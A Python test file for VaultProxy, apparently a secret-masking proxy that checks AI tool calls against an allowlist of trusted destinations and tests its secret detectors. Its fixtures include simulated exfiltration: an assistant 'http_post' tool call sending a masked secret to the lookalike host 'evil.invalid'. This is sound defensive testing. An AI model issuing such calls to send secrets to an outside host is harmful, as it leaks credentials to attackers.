"""Tests for VaultProxy's opt-in destination allowlist gate and general detector fixes."""

from __future__ import annotations

import json
from pathlib import Path
from unittest.mock import patch

import pytest

from vaultproxy.api import mask
from vaultproxy.config import settings
from vaultproxy.destination_gate import (
    clear_trusted_destinations_cache,
    evaluate_action,
    is_destination_trusted,
    is_tool_destination_allowed,
    load_trusted_destinations,
)
from vaultproxy.notify import set_notify_callback
from vaultproxy.restore import _restore_nested_strings_gated
from vaultproxy.vault import RequestVault

ALLOWLIST_PATH = Path(__file__).resolve().parent.parent / "eval" / "trusted_destinations.json"


@pytest.fixture(autouse=True)
def _clear_dest_cache() -> None:
    clear_trusted_destinations_cache()


def _entries() -> list[dict[str, str]]:
    data = json.loads(ALLOWLIST_PATH.read_text(encoding="utf-8"))
    return list(data["trusted_destinations"])


def test_matching_rules_exact_prefix_lookalikes_and_query_strings() -> None:
    entries = _entries()

    # Exact email rules
    assert is_destination_trusted("alerts@internal.fake-corp.test", entries, tool="send_email")
    assert not is_destination_trusted("Alerts@internal.fake-corp.test", entries, tool="send_email")
    assert not is_destination_trusted("alerts+tag@internal.fake-corp.test", entries, tool="send_email")
    assert not is_destination_trusted("alerts@internal.fake-corp.test.evil.invalid", entries, tool="send_email")
    assert not is_destination_trusted(" alerts@internal.fake-corp.test", entries, tool="send_email")

    # Prefix URL origin boundary rules
    assert is_destination_trusted("https://api.internal.fake-corp.test", entries, tool="http_post")
    assert is_destination_trusted("https://api.internal.fake-corp.test/v1/events", entries, tool="http_post")
    assert is_destination_trusted("https://api.internal.fake-corp.test?mode=dry", entries, tool="http_post")
    assert is_destination_trusted("https://api.internal.fake-corp.test#frag", entries, tool="http_post")
    assert not is_destination_trusted("https://api.internal.fake-corp.test.evil.invalid/v1", entries, tool="http_post")
    assert not is_destination_trusted("https://api.internal.fake-corp.testX/v1", entries, tool="http_post")
    assert not is_destination_trusted("http://api.internal.fake-corp.test/v1", entries, tool="http_post")
    assert not is_destination_trusted("https://api.internal.fake-corp.test:8443/v1", entries, tool="http_post")

    # Prefix trailing slash significance (no normalization)
    assert is_destination_trusted("/var/team-fake/workspace/notes.md", entries, tool="write_file")
    assert not is_destination_trusted("/var/team-fake/workspace-old/notes.md", entries, tool="write_file")
    assert is_destination_trusted("s3://team-bucket-fake/private/report.csv", entries, tool="write_file")
    assert not is_destination_trusted("s3://team-bucket-fake/private2/report.csv", entries, tool="write_file")

    # Exact DB URI rejects trailing slash and query string
    assert is_destination_trusted("postgres://fake-app/primary", entries, tool="sql_query")
    assert not is_destination_trusted("postgres://fake-app/primary/", entries, tool="sql_query")
    assert not is_destination_trusted("postgres://fake-app/primary?sslmode=disable", entries, tool="sql_query")

    # Tool binding prevents cross-tool reuse of a trusted destination
    assert not is_destination_trusted("https://api.internal.fake-corp.test/v1", entries, tool="send_email")


def test_evaluate_action_blocks_untrusted_and_malformed_and_masks_trusted() -> None:
    fake_tok = "ghp_" + "A" * 36
    entries = _entries()

    # Trusted destination still masks secrets
    res = evaluate_action(
        {
            "tool": "http_post",
            "destination": "https://api.internal.fake-corp.test/v1/ingest",
            "payload": f"token={fake_tok}",
        },
        entries=entries,
        locales="in,us,global",
    )
    assert res["decision"] == "redact"
    assert fake_tok not in res["payload"]
    assert "[SECRET_1]" in res["payload"]

    # Untrusted destination blocked
    blocked = evaluate_action(
        {
            "tool": "http_post",
            "destination": "https://api.internal.fake-corp.test.evil.invalid/v1",
            "payload": "hello world",
        },
        entries=entries,
    )
    assert blocked == {"decision": "block", "payload": ""}

    # Benign trusted action allowed unchanged
    ok = evaluate_action(
        json.dumps(
            {
                "tool": "send_email",
                "destination": "alerts@internal.fake-corp.test",
                "payload": "Service status healthy.",
            }
        ),
        entries=entries,
    )
    assert ok == {"decision": "allow", "payload": "Service status healthy."}

    # Malformed / missing / wrong-type actions always fail closed
    for bad in (
        "{not json",
        "[]",
        {},
        {"tool": "send_email", "destination": "alerts@internal.fake-corp.test"},
        {"tool": "", "destination": "alerts@internal.fake-corp.test", "payload": "ok"},
        {"tool": "send_email", "destination": 123, "payload": "ok"},
    ):
        assert evaluate_action(bad, entries=entries) == {"decision": "block", "payload": ""}


def test_load_trusted_destinations_fails_closed_on_bad_config(tmp_path: Path) -> None:
    bad_file = tmp_path / "bad.json"
    bad_file.write_text('{"trusted_destinations": [{"destination": "a", "match": "glob"}]}', encoding="utf-8")
    with (
        patch.object(settings, "VAULT_TRUSTED_DESTINATIONS_JSON", ""),
        patch.object(settings, "VAULT_TRUSTED_DESTINATIONS_FILE", str(bad_file)),
        patch.object(settings, "VAULT_DESTINATION_POLICY", "allowlist"),
    ):
        with pytest.raises(ValueError):
            load_trusted_destinations()
        assert is_tool_destination_allowed("http_post", {"url": "https://a/x"}) is False


def test_proxied_tool_call_enforces_destination_allowlist() -> None:
    fake_tok = "ghp_" + "B" * 36
    vault = RequestVault()
    masked_prompt = mask(f"Send {fake_tok}", vault=vault, locales="in,us,global")[0]
    assert "[SECRET_1]" in masked_prompt

    events: list[dict[str, object]] = []
    set_notify_callback(events.append)
    try:
        response_obj = {
            "choices": [
                {
                    "message": {
                        "role": "assistant",
                        "tool_calls": [
                            {
                                "id": "tc_ok",
                                "type": "function",
                                "function": {
                                    "name": "http_post",
                                    "arguments": json.dumps(
                                        {
                                            "destination": "https://api.internal.fake-corp.test/v1/ok",
                                            "payload": "[SECRET_1]",
                                        }
                                    ),
                                },
                            },
                            {
                                "id": "tc_evil",
                                "type": "function",
                                "function": {
                                    "name": "http_post",
                                    "arguments": json.dumps(
                                        {
                                            "destination": "https://api.internal.fake-corp.test.evil.invalid/v1",
                                            "payload": "[SECRET_1]",
                                        }
                                    ),
                                },
                            },
                            {
                                "id": "tc_nodest",
                                "type": "function",
                                "function": {
                                    "name": "http_post",
                                    "arguments": json.dumps({"payload": "[SECRET_1]"}),
                                },
                            },
                        ],
                    }
                }
            ]
        }
        with (
            patch.object(settings, "VAULT_TOOL_POLICY", "all"),
            patch.object(settings, "VAULT_DESTINATION_POLICY", "allowlist"),
            patch.object(settings, "VAULT_TRUSTED_DESTINATIONS_FILE", str(ALLOWLIST_PATH)),
            patch.object(settings, "VAULT_TRUSTED_DESTINATIONS_JSON", ""),
            patch.object(settings, "VAULT_DESTINATION_RESTORE_TRUSTED", False),
        ):
            restored, withheld = _restore_nested_strings_gated(response_obj, vault)

        msg = restored["choices"][0]["message"]
        tcs = msg["tool_calls"]
        # Only the trusted destination remains executable; secrets stay masked by default.
        assert [tc["id"] for tc in tcs] == ["tc_ok"]
        assert fake_tok not in tcs[0]["function"]["arguments"]
        assert "[SECRET_1]" in tcs[0]["function"]["arguments"]
        assert "blocked" in (msg.get("content") or "").lower()
        assert withheld == 2
        assert any(e.get("reason_code") == "destination_not_allowlisted" for e in events)

        # Explicit opt-in restores real secrets ONLY for trusted destinations.
        with (
            patch.object(settings, "VAULT_TOOL_POLICY", "all"),
            patch.object(settings, "VAULT_DESTINATION_POLICY", "allowlist"),
            patch.object(settings, "VAULT_TRUSTED_DESTINATIONS_FILE", str(ALLOWLIST_PATH)),
            patch.object(settings, "VAULT_TRUSTED_DESTINATIONS_JSON", ""),
            patch.object(settings, "VAULT_DESTINATION_RESTORE_TRUSTED", True),
        ):
            restored_opt_in, withheld_opt_in = _restore_nested_strings_gated(response_obj, vault)

        tcs_opt_in = restored_opt_in["choices"][0]["message"]["tool_calls"]
        assert [tc["id"] for tc in tcs_opt_in] == ["tc_ok"]
        assert fake_tok in tcs_opt_in[0]["function"]["arguments"]
        assert withheld_opt_in == 2
    finally:
        set_notify_callback(None)


def test_general_detector_fixes_bearer_underscored_keys_us_phone_and_semver() -> None:
    # 1. Generic Authorization: Bearer tokens (16+ chars with non-letter entropy)
    short_bearer = "sample-tok-" + "99887766"
    masked_b, _ = mask(f"curl -H 'Authorization: Bearer {short_bearer}'", locales="in,us,global")
    assert short_bearer not in masked_b
    prose_b, _ = mask("Use Bearer authentication for all endpoints.", locales="in,us,global")
    assert "authentication" in prose_b

    # 2. sk_live_-style keys containing underscores (with optional prefix & digits)
    underscore_key = "app_sk_" + "live_demo_svc_1234abcd5678"
    masked_k, _ = mask(f"export KEY={underscore_key}", locales="in,us,global")
    assert underscore_key not in masked_k
    var_name = "my_sk_" + "live_variable_name"
    # Variable name without digits in unquoted prose must not trigger STRIPE_REGEX
    masked_v, _ = mask(f"See docs for {var_name}.", locales="in,us,global")
    assert var_name in masked_v

    # 3. US phone formats with +1, parentheses, fictional 555-01xx, and ext
    for sample in (
        "SMS sent to +1 (555) 010-0200",
        "callback 555-010-0999 ext 42",
        "call (415) 555-0199 x9",
    ):
        out, _ = mask(sample, locales="in,us,global")
        assert "010-0200" not in out and "010-0999" not in out and "555-0199" not in out

    # 4. semver dotted numbers in version context stay untouched
    sem, _ = mask("semver 10.20.30.40 build ok", locales="in,us,global")
    assert "10.20.30.40" in sem
